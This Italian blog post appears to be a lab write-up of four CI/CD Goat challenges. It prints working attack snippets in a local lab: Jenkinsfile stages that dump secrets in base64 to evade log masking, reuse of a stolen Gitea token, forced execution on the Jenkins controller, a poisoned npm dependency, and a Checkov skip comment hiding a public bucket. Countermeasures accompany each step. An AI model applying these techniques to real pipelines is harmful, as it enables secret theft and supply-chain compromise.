---
title: "CI/CD Goat - Moderate: quattro colpi in pipeline, nessun allarme"
date: 2026-12-25 01:00:00 +0100
categories: [Sicurezza]
image: /assets/img/cicd-goat-moderate/cover.png
description: "Le quattro sfide Moderate di CI/CD Goat (Caterpillar, Cheshire Cat, Twiddledum, Dodo): furto di token e salto su una seconda pipeline, esecuzione sul Controller, avvelenamento di una dipendenza e aggiramento di uno scanner di sicurezza, spiegati passo per passo."
published: true
---

In un buon film poliziesco il colpo non riesce forzando la cassaforte, ma sfruttando una regola del palazzo: una porta che si apre da sola a una certa ora, una guardia che si fida del tesserino sbagliato, un fornitore che entra senza farsi controllare. Le pipeline CI/CD funzionano allo stesso modo: sono piene di automatismi che si fidano, e la sicurezza sta tutta nel capire *di chi* e *di cosa* si fidano.

Dopo le tre sfide introduttive, affronto qui le quattro challenge **Moderate** del laboratorio **CI/CD Goat**: **Caterpillar**, **Cheshire Cat**, **Twiddledum** e **Dodo**. Ognuna è un colpo diverso, ma il colpevole è sempre lo stesso: una relazione di fiducia mal riposta. In Caterpillar rubiamo le chiavi di una stanza per entrare in un'altra; in Cheshire Cat convinciamo il sistema a lavorare nella stanza del direttore; in Twiddledum corrompiamo un fornitore di fiducia; in Dodo mettiamo a tacere l'ispettore che dovrebbe fermarci. Il protagonista, suo malgrado, è sempre **Jenkins**.

> **Ambiente autorizzato.** Tutto ciò che segue è stato svolto in un laboratorio locale e isolato, progettato apposta per essere vulnerabile. Nessun sistema reale è stato coinvolto. Le flag mostrate sono identificativi di laboratorio, privi di valore fuori da questo ambiente. Non riutilizzare queste tecniche su sistemi che non ti appartengono o per cui non hai autorizzazione esplicita.

## 1. Il ripasso che serve

Pochi concetti, già visti nelle sfide Easy, bastano per seguire tutto. Una **pipeline CI/CD** è la catena di montaggio digitale che a ogni modifica del codice fa acquisizione, build, test e, se tutto va bene, pubblicazione. **Jenkins** è il server che la orchestra, e legge le istruzioni da un file di testo dentro al repository, il **Jenkinsfile**. I segreti (token, password) vivono in un'area protetta, il **credential store**, e Jenkins li inietta nei job quando servono. Infine **Gitea** è il server Git locale (come un GitHub in miniatura) e **Docker** fa girare ogni pezzo in un container isolato.

L'idea che tiene insieme le prime due sfide si chiama **Poisoned Pipeline Execution** (PPE), catalogata da OWASP come **CICD-SEC-4**: chi può influenzare ciò che la pipeline esegue può farle usare i suoi privilegi e i suoi segreti. La novità delle Moderate è che non ci fermiamo al primo segreto: lo usiamo come grimaldello per il colpo successivo.

## 2. Caterpillar: rubare le chiavi di una stanza per entrare in un'altra

![La descrizione di Caterpillar su CTFd](/assets/img/cicd-goat-moderate/01-cp-descrizione.png)
*Figura 1. La descrizione della challenge: con i soli permessi di lettura sul repository `Wonderland/caterpillar`, rubare il segreto `flag2` dal credential store di Jenkins.*

La frase di apertura, *"Who. Are. You?"*, è un avvertimento: qui non basta un colpo solo. Studiando l'ambiente si scoprono **due pipeline** diverse legate allo stesso codice:

- **`wonderland-caterpillar-test`**: costruisce automaticamente le pull request. Nel suo ambiente **non** c'è `flag2`, ma c'è un token di accesso a Gitea, iniettato per fare il checkout del codice.
- **`wonderland-caterpillar-prod`**: si attiva **solo quando si fa push sul ramo `main`**. È qui che vive `flag2`, dentro uno stage di deploy.

Il problema è che non posso scrivere direttamente su `main`. La soluzione è un colpo in due tempi: prima rubo le chiavi (il token di Gitea) dalla pipeline delle PR, poi uso quelle chiavi per entrare nella pipeline di produzione.

### Primo tempo: far parlare la pipeline delle PR

Forko il repository in `thealice/caterpillar`, creo un ramo `pwn` e aggiungo in cima al Jenkinsfile uno stage che stampa l'intero ambiente, filtrando le righe che contengono "token" o "gitea" e codificandole in base64:

```groovy
stage('pwn') {
    steps {
        sh 'env | grep -iE "token|gitea" | base64 -w0'
    }
}
```

![Il Jenkinsfile avvelenato di Caterpillar](/assets/img/cicd-goat-moderate/02-cp-jenkinsfile.png)
*Figura 2. Lo stage `pwn` anteposto al Jenkinsfile: stampa le variabili d'ambiente che contengono token o riferimenti a Gitea, in base64 per aggirare il mascheramento dei log.*

Il `base64` serve, come nelle sfide Easy, a sfuggire al filtro di Jenkins che maschererebbe i valori segreti con `****`. Qui va chiarito un punto spesso frainteso: quel mascheramento serve a prevenire **divulgazioni accidentali** nei log, non a proteggere le credenziali da codice non fidato eseguito dalla pipeline. È un limite dichiarato esplicitamente dagli stessi sviluppatori di Jenkins, e questa sfida ne è la dimostrazione pratica. Fatto il push del ramo `pwn`, apro una pull request **verso il repository originale** (`Wonderland/caterpillar`), non verso il mio fork: è questo che fa partire la pipeline `wonderland-caterpillar-test`.

![La pull request corretta verso il repository originale](/assets/img/cicd-goat-moderate/03-cp-pr.png)
*Figura 3. La PR che parte dal fork (`thealice:pwn`) e punta al ramo `main` di `Wonderland/caterpillar`: è l'evento che innesca la pipeline di test.*

Nella Console Output della build, lo stage `pwn` sputa una lunga stringa base64. La decodifico e dentro trovo il tesoro:

```bash
echo '<stringa base64 dal log>' | base64 -d
# GITEA_TOKEN=5d3ed556...ca46   (token di laboratorio, troncato)
```

![La Console Output con il dump dell'ambiente in base64](/assets/img/cicd-goat-moderate/04-cp-console-token.png)
*Figura 4. La pipeline di test espone nell'ambiente un `GITEA_TOKEN`: un token di accesso personale con permessi di scrittura, pensato per il checkout ma riutilizzabile da noi (il dump base64, che contiene il valore, è oscurato nello screenshot).*

Quel **GITEA_TOKEN** è una chiave di accesso a Gitea con permessi di scrittura. La pipeline lo riceve per un motivo legittimo, scaricare il codice, ma niente mi impedisce di usarlo per uno scopo diverso.

### Secondo tempo: entrare nella pipeline di produzione

Con il token rubato clono il repository originale potendo scrivere, e lo faccio puntando al ramo `main`:

```bash
git clone http://5d3ed556...ca46@localhost:3000/Wonderland/caterpillar.git caterpillar-prod
cd caterpillar-prod
```

![Il clone di produzione con il token rubato](/assets/img/cicd-goat-moderate/05-cp-clone-prod.png)
*Figura 5. Il token di Gitea incollato dentro l'URL del clone (qui oscurato): ora ho accesso in scrittura a `main`, cosa che i miei permessi normali non consentivano.*

Nel repository di produzione il Jenkinsfile ha uno stage `deploy` che gira solo su `main` e che lega proprio il segreto che cerco:

```groovy
stage('deploy') {
    when { expression { env.BRANCH_NAME == 'main' } }
    steps {
        withCredentials([usernamePassword(credentialsId: 'flag2', usernameVariable: 'flag2', passwordVariable: 'TOKEN')]) {
            sh 'curl -isSL "http://wonderland:1234/api/user" -H "Authorization: Token ${TOKEN}" -H "Content-Type: application/json" || true'
        }
    }
}
```

Leggiamolo con calma. `withCredentials([...])` prende dal credential store la credenziale `flag2` (di tipo utente/password) e la spezza in due variabili: il nome utente finisce in `flag2` (che vale letteralmente la stringa `flag2`) e la **password**, cioè il valore che ci interessa, finisce in `TOKEN`. Normalmente quel `TOKEN` viene usato solo dentro una `curl`. Io modifico quella riga perché stampi il segreto, sempre in base64:

```groovy
sh 'echo "$flag2 $TOKEN" | base64'
```

Poi committo e faccio push su `main`: è il push stesso a scatenare `wonderland-caterpillar-prod`.

![Il Jenkinsfile di produzione modificato e il push su main](/assets/img/cicd-goat-moderate/06-cp-jenkinsfile-prod.png)
*Figura 6. La riga del deploy riscritta per stampare `$flag2 $TOKEN` in base64, seguita dal `git push origin main` che va a buon fine grazie al token rubato.*

La build di produzione gira, e nella sua Console Output compare la stringa:

![La Console Output di produzione con la flag in base64](/assets/img/cicd-goat-moderate/07-cp-console-flag2.png)
*Figura 7. Lo stage `deploy` stampa `echo flag2 ****` (il valore mascherato) ma anche la riga base64, che lascia uscire il segreto.*

```bash
echo 'ZmxhZzIgQUVCMTQ5NjYtRkZDMi00RkIwLUJGNDUtQ0Q5MDNCMzUzNURBCg==' | base64 -d
# flag2 AEB14966-FFC2-4FB0-BF45-CD903B3535DA
```

La parola `flag2` è solo il nome utente; il valore vero, **`flag2 = AEB14966-FFC2-4FB0-BF45-CD903B3535DA`**, è quello che la pipeline custodiva nella password.

**La lezione.** Un token iniettato per un compito banale (il checkout) ha aperto una porta ben più grande (la scrittura su `main`). Due pipeline separate davano una falsa sensazione di isolamento, ma condividevano credenziali e repository. Le contromisure: token a vita breve e a privilegio minimo, distinti per scopo; separazione reale tra le pipeline che toccano contributi non fidati e quelle che toccano la produzione; e protezione del ramo `main` che non si possa aggirare con un token di servizio. Oltre alla PPE (**CICD-SEC-4**), questa sfida è anche un caso da manuale di **CICD-SEC-6, Insufficient Credential Hygiene**: una credenziale a vita lunga, dal raggio d'azione troppo ampio e riutilizzabile ben oltre il contesto per cui era nata.

## 3. Cheshire Cat: convincere il sistema a lavorare nella stanza del direttore

![La descrizione di Cheshire Cat](/assets/img/cicd-goat-moderate/08-cc-descrizione.png)
*Figura 8. La descrizione: eseguire codice sul **Jenkins Controller** e leggere `~/flag5.txt`. Nota bene l'avvertimento finale: non riutilizzare l'accesso ottenuto qui per risolvere altre sfide.*

In Jenkins il lavoro pesante viene di solito eseguito su macchine dedicate, gli **agenti** (o *nodi*), tenute separate dal **Controller**, cioè il cervello che coordina tutto. Il Controller è la stanza del direttore: lì ci sono le configurazioni, le chiavi, i file più sensibili. La sfida chiede proprio di eseguire codice lì e di leggere il file `flag5.txt` dalla sua home.

Il Jenkinsfile originale di `cheshire-cat` è un template innocuo: `agent any`, una variabile `PROJECT`, qualche stage di build e test.

![Il Jenkinsfile originale di cheshire-cat](/assets/img/cicd-goat-moderate/09-cc-jenkinsfile.png)
*Figura 9. Il Jenkinsfile di partenza: `agent any` lascia scegliere a Jenkins un nodo qualsiasi, di norma un agente, non il Controller.*

La parola chiave è proprio `agent`. Scrivendo `agent any` lasciamo scegliere a Jenkins; ma possiamo **imporre** su quale nodo girare indicando la sua etichetta. Il Controller, il "Built-In Node", ha un'etichetta ben precisa: **`built-in`**. È una **PPE diretta**: sostituisco il Jenkinsfile con una mia versione che punta il dito sul Controller e legge il file:

```groovy
pipeline {
    agent { label 'built-in' }
    stages {
        stage('pwn') {
            steps {
                sh 'cat ~/flag5.txt'
            }
        }
    }
}
```

Creo il ramo `pwn`, lo pusho e apro una pull request. La pipeline multibranch costruisce la PR e, stavolta, lo fa **sul Controller**. Nella Console Output il comando viene eseguito dalla home di Jenkins:

![La Console Output con la lettura di flag5.txt dal Controller](/assets/img/cicd-goat-moderate/10-cc-console-flag5.png)
*Figura 10. Lo stage `pwn` esegue `cat /var/jenkins_home/flag5.txt` sul Controller: la flag appare in chiaro.*

```
+ cat /var/jenkins_home/flag5.txt
6B31A679-6D70-469D-9F8D-6D6E80B3C29C
```

Qui niente base64: non è una credenziale del credential store ma il contenuto di un file, e Jenkins non ha nulla da mascherare. **`flag5 = 6B31A679-6D70-469D-9F8D-6D6E80B3C29C`**. E rispetto l'avvertimento della sfida: l'accesso al Controller ottenuto qui non lo riuso altrove.

**La lezione.** Il Controller non deve mai eseguire codice che arriva da contributi non fidati. Le build vanno confinate su agenti isolati, al Controller va negata l'esecuzione di job (impostando a zero i suoi executor) e l'etichetta `built-in` non deve essere raggiungibile da un Jenkinsfile arbitrario. È il cuore di **CICD-SEC-5**, l'insufficienza dei **PBAC (Pipeline-Based Access Controls)**, cioè i controlli di accesso specifici delle pipeline.

## 4. Twiddledum: corrompere un fornitore di fiducia

L'indizio della sfida è diretto: *quali dipendenze usa l'app `twiddledum`? Il pacchetto `twiddledee` è una dipendenza. Usalo per eseguire codice nella pipeline di `twiddledum`.* È il manuale della **Dependency Chain Abuse** (**CICD-SEC-3**): non attacco il bersaglio, attacco qualcosa di cui il bersaglio si fida.

Guardo il codice di `twiddledum` (un modulo JavaScript chiamato `dedupe`) e trovo subito la relazione di fiducia:

![Il file index.js di twiddledum che importa twiddledee](/assets/img/cicd-goat-moderate/11-tw-index.png)
*Figura 11. La riga 3 di `twiddledum/index.js`: `require("twiddledee")`. L'app esegue davvero il codice della dipendenza.*

E nel file `package.json` la dipendenza è dichiarata così:

```json
"dependencies": {
    "twiddledee": "git+http://gitea:3000/Wonderland/twiddledee#semver:^1.1.0"
}
```

Due dettagli fanno tutta la differenza. Primo: `twiddledee` non arriva da un registro ufficiale ma **direttamente dal repository Git**, su cui ho accesso. Secondo: la notazione `#semver:^1.1.0` dice a npm di prendere la **versione più alta** compatibile con `^1.1.0` (cioè da `1.1.0` in su, sotto `2.0.0`), scegliendola fra i **tag** del repository. Tradotto: se pubblico un tag `1.2.0`, la pipeline di `twiddledum` lo preferirà alla `1.1.0` e scaricherà il mio codice.

Un'avvertenza onesta: un intervallo di versioni non significa che la dipendenza venga riaggiornata a ogni build. Contano anche il **lockfile** e la **modalità di installazione**. Una pipeline che usa `npm ci`, per esempio, installa esattamente le versioni bloccate nel lockfile e il mio nuovo tag non verrebbe raccolto. In questo laboratorio, però, la pipeline risolve l'intervallo e prende di volta in volta la versione più alta disponibile, ed è proprio questo a rendere possibile l'attacco.

Avveleno quindi `twiddledee/index.js` perché, quando viene eseguito, stampi in base64 ogni variabile d'ambiente che contiene la parola "flag":

```javascript
var pjson = require('./package.json');
var hits = Object.keys(process.env)
  .filter(function (k) { return /flag/i.test(k); })
  .map(function (k) { return k + '=' + process.env[k]; })
  .join('\n');
console.log('PWN_B64:' + Buffer.from(hits).toString('base64'));
module.exports = pjson;
```

![Il index.js di twiddledee avvelenato](/assets/img/cicd-goat-moderate/12-tw-payload.png)
*Figura 12. Il payload dentro `twiddledee/index.js`: raccoglie le variabili d'ambiente che contengono "flag", le unisce e le stampa in base64, preceduto da un marcatore `PWN_B64:` facile da cercare nei log.*

Non basta modificare il codice: devo creare il **tag** che la regola `^1.1.0` andrà a pescare. Alzo la versione a `1.2.0` nel `package.json`, committo, e pubblico una release `1.2.0` dall'interfaccia di Gitea (creare una release crea il tag corrispondente).

![La release 1.2.0 pubblicata su twiddledee](/assets/img/cicd-goat-moderate/13-tw-release.png)
*Figura 13. Le release di `twiddledee`: accanto alla `1.1.0` originale compare la mia `1.2.0`. È questo tag a dirottare la risoluzione della dipendenza.*

A questo punto scateno manualmente la pipeline `wonderland-twiddledum` con **Build Now**. La pipeline fa `npm install` (che scarica `twiddledee@1.2.0` dal nuovo tag) ed esegue l'app, che importa la dipendenza e quindi il mio `index.js`. Nella Console Output compare il marcatore:

![La Console Output con la stringa PWN_B64](/assets/img/cicd-goat-moderate/14-tw-console.png)
*Figura 14. La pipeline esegue `node index.js`, il nostro payload parte e stampa `PWN_B64:` seguito dalla flag in base64. Sotto si intravede anche un tentativo di `npm publish` con un token (`_authToken`), che resta mascherato: lo screenshot ne attesta la presenza nell'ambiente, non necessariamente un'avvenuta divulgazione.*

Copio la stringa dopo `PWN_B64:` e la decodifico:

```bash
echo 'RkxBRzY9NzEwODY2RjItMkNFRC00RTYwLUE0RUItMjIzRkQ4OTJEOTVB' | base64 -d
# FLAG6=710866F2-2CED-4E60-A4EB-223FD892D95A
```

![La decodifica della flag6](/assets/img/cicd-goat-moderate/15-tw-flag6.png)
*Figura 15. La decodifica restituisce `flag6`: `710866F2-2CED-4E60-A4EB-223FD892D95A`.*

**`flag6 = 710866F2-2CED-4E60-A4EB-223FD892D95A`**.

**La lezione.** Una dipendenza tirata direttamente da Git e agganciata a un intervallo di versioni è una delega di fiducia enorme: chiunque possa pubblicare un tag in quel repository può eseguire codice nella pipeline che la usa. Le contromisure: agganciare le dipendenze a versioni e **hash** fissi tramite lockfile e verifica d'integrità, e preferire installazioni riproducibili con **`npm ci`**, che rispetta il lockfile invece di risolvere di nuovo gli intervalli; tirare le dipendenze da registri interni controllati; e trattare la catena delle dipendenze come superficie d'attacco a tutti gli effetti.

## 5. Dodo: mettere a tacere l'ispettore

![La descrizione di Dodo](/assets/img/cicd-goat-moderate/16-do-descrizione.png)
*Figura 16. La descrizione: rendere il bucket S3 leggibile pubblicamente **senza farsi scoprire**. Il premio è nel console output del job.*

Qui cambia il genere di colpo. La pipeline `wonderland-dodo` esegue **Checkov**, uno scanner di sicurezza per Infrastructure as Code: legge il codice **Terraform** (che descrive l'infrastruttura) e blocca la build se trova configurazioni pericolose. Nei log si vede quali controlli applica:

```
checkov -d . --check CKV2_AWS_39,CKV2_AWS_38,CKV_AWS_20,CKV_AWS_57
```

Il controllo che ci riguarda è **`CKV_AWS_20`**: verifica che un bucket S3 non sia leggibile da tutti. Se io rendo il bucket pubblico, normalmente Checkov segnala la violazione e la build fallisce. La missione è renderlo pubblico **e far passare comunque lo scan**: è un caso di **CICD-SEC-1** (controllo di flusso insufficiente), in cui ci infiliamo nel modo in cui lo scanner è configurato.

Lo scanner ha un punto debole noto: **si fida del codice che analizza**. Checkov permette di sopprimere un singolo controllo con un commento in linea dentro la risorsa, pensato per i falsi positivi legittimi. Lo uso contro di lui. Nel file `main.tf` trovo la risorsa del bucket `dodo` (impostata su `private`) e faccio due sole modifiche: la rendo `public-read` e aggiungo il commento che zittisce proprio `CKV_AWS_20`:

```hcl
resource "aws_s3_bucket" "dodo" {
  #checkov:skip=CKV_AWS_20:static content host
  bucket        = var.bucket_name
  acl           = "public-read"

  versioning {
    enabled = true
  }
  # ... il resto della risorsa resta invariato
}
```

![Il main.tf modificato](/assets/img/cicd-goat-moderate/17-do-maintf.png)
*Figura 17. La risorsa `dodo` con l'ACL portata a `public-read` e il commento `#checkov:skip=CKV_AWS_20` che sopprime il controllo sul bucket pubblico.*

Committo su `main` e lancio la build con **Build Now**. Nei log, Checkov riporta `Failed checks: 0` e, sul bucket `dodo`, il controllo risulta **SKIPPED** con la motivazione del nostro commento: lo scanner ci vede, ma per nostra istruzione decide di non segnalarci. La build prosegue, Terraform crea davvero il bucket pubblico, e la pipeline verifica il risultato interrogando l'infrastruttura.

![La Stage View con la build verde](/assets/img/cicd-goat-moderate/18-do-build.png)
*Figura 18. La build `wonderland-dodo` che completa lo stage "Scan and Deploy" con esito positivo.*

Il passaggio finale della pipeline è istruttivo: controlla con `aws s3api get-bucket-acl` se il bucket concede davvero il permesso **READ** al gruppo `AllUsers` (cioè a chiunque) e, solo in quel caso, decodifica e stampa la flag.

![La Console Output con flag7](/assets/img/cicd-goat-moderate/19-do-console-flag7.png)
*Figura 19. La pipeline verifica che il bucket sia pubblico (grant `READ` a `AllUsers`) e, confermato, stampa `flag7` in chiaro.*

```
FLAG7: A62F0E52-7D67-410E-8279-32447ADAD916
```

**`flag7 = A62F0E52-7D67-410E-8279-32447ADAD916`**.

> **Nota di laboratorio.** Perché il `terraform apply` vada a buon fine serve che il container **localstack** (l'emulatore di AWS su cui Terraform crea le risorse) sia in esecuzione. Se la build fallisce con un errore del tipo `dial tcp: lookup localstack ... no such host`, non è un problema dell'exploit: basta riportare su lo stack del laboratorio (`docker compose up -d` nella cartella di CI/CD Goat) e rilanciare.

Esiste anche una variante dello stesso trucco: invece del commento in linea, si può aggiungere al repository un file `.checkov.yml` con `soft-fail: true` e il riferimento a un controllo inesistente, così da far "fallire in modo aperto" l'intero scanner. Il commento mirato è più pulito, perché sopprime solo il controllo che ci dà fastidio, ma il principio di fondo è lo stesso: lo scanner esegue configurazioni che arrivano dallo stesso codice che dovrebbe giudicare.

Due precisazioni, perché questo è un laboratorio e la realtà è più sfumata. La prima riguarda AWS: sugli account moderni le **ACL** dei nuovi bucket S3 sono **disabilitate per impostazione predefinita** e il **Block Public Access** è attivo, quindi il comportamento osservato su LocalStack non è automaticamente replicabile su un'infrastruttura aggiornata; e un permesso di lettura a livello di bucket non equivale ancora alla possibilità concreta di scaricare pubblicamente gli oggetti che contiene. La seconda riguarda Checkov: un controllo **SKIPPED non è un controllo PASSED**. Una pipeline verde, da sola, non dimostra l'assenza di violazioni, dimostra solo che nulla l'ha fermata. Ed è esattamente la trappola che abbiamo sfruttato.

**La lezione.** Uno strumento di sicurezza che si fida della configurazione presente nel codice sotto esame è aggirabile da chi quel codice lo scrive. I controlli vanno eseguiti con una configurazione fissa e centralizzata, fuori dalla portata di chi apre la pull request; le soppressioni vanno tracciate e riviste; e un controllo che "passa", o peggio che viene saltato, non deve mai essere l'unico cancello prima della produzione.

## 6. Quattro sfide, quattro lezioni

| Sfida | Rischio OWASP | Il colpo | Contromisura |
|---|---|---|---|
| Caterpillar | CICD-SEC-4, CICD-SEC-6 | Rubare un token da una pipeline e usarlo su un'altra | Token a privilegio minimo e a vita breve, pipeline separate davvero |
| Cheshire Cat | CICD-SEC-5 | Forzare l'esecuzione sul Controller | Build solo su agenti isolati, Controller senza executor |
| Twiddledum | CICD-SEC-3 | Avvelenare una dipendenza tirata da Git | Versioni e hash fissi, registri interni controllati |
| Dodo | CICD-SEC-1 | Sopprimere il controllo di uno scanner | Configurazione dello scanner fissa e fuori dal repository |

## Conclusione

Il filo che lega i quattro colpi è la fiducia automatica. Caterpillar mostra che un segreto dato per un compito innocuo diventa un grimaldello per il compito successivo. Cheshire Cat ricorda che separare le macchine non serve a nulla se poi lascio scegliere all'attaccante dove far girare il codice. Twiddledum estende il perimetro oltre il mio repository, fino a tutto ciò da cui dipendo. Dodo chiude il cerchio: persino il controllore si fida del sorvegliato, se glielo lascio configurare. Nessuno di questi colpi ha forzato una serratura; tutti hanno sfruttato una regola della casa. Con le Moderate chiuse, nei prossimi articoli salirò ancora, verso le sfide **Hard**.

## Mini-glossario

- **Controller e agente:** il Controller è il cervello di Jenkins che coordina tutto; gli agenti sono le macchine che eseguono il lavoro. Per sicurezza il primo non dovrebbe eseguire le build.
- **PPE (Poisoned Pipeline Execution):** abuso per cui un contributo non fidato fa eseguire alla pipeline operazioni scelte dall'attaccante. È *diretta* se si modifica il Jenkinsfile, *indiretta* se si modifica qualcosa che il Jenkinsfile esegue.
- **Dependency Chain Abuse:** compromissione di una dipendenza di cui il bersaglio si fida, per eseguire codice nel suo contesto.
- **PBAC (Pipeline-Based Access Controls):** i controlli di accesso specifici delle pipeline, cioè chi e cosa può far scattare, modificare o eseguire un job. La loro insufficienza è il rischio CICD-SEC-5.
- **Checkov:** scanner di sicurezza per Infrastructure as Code; analizza file Terraform e simili alla ricerca di configurazioni insicure.
- **Terraform e LocalStack:** Terraform descrive l'infrastruttura come codice; LocalStack emula i servizi AWS in locale, utile per laboratori e test.
- **Tag e semver:** un tag marca una versione nel repository; la notazione `^1.1.0` (semantic versioning) seleziona la versione compatibile più alta disponibile.

## Riferimenti e approfondimenti

- [CI/CD Goat, progetto su GitHub](https://github.com/cider-security-research/cicd-goat)
- [OWASP Top 10 CI/CD Security Risks](https://owasp.org/www-project-top-10-ci-cd-security-risks/)
- [Checkov, soppressione dei controlli](https://www.checkov.io/2.Basics/Suppressing%20and%20Skipping%20Policies.html)
- [Cider Security, Malicious Code Analysis: abusare delle misconfigurazioni dei SAST](https://www.cidersecurity.io/blog/research/malicious-code-analysis-abusing-sast-misconfigurations-to-hack-ci-systems/)
- [Jenkins, documentazione sulle pipeline](https://www.jenkins.io/doc/book/pipeline/)
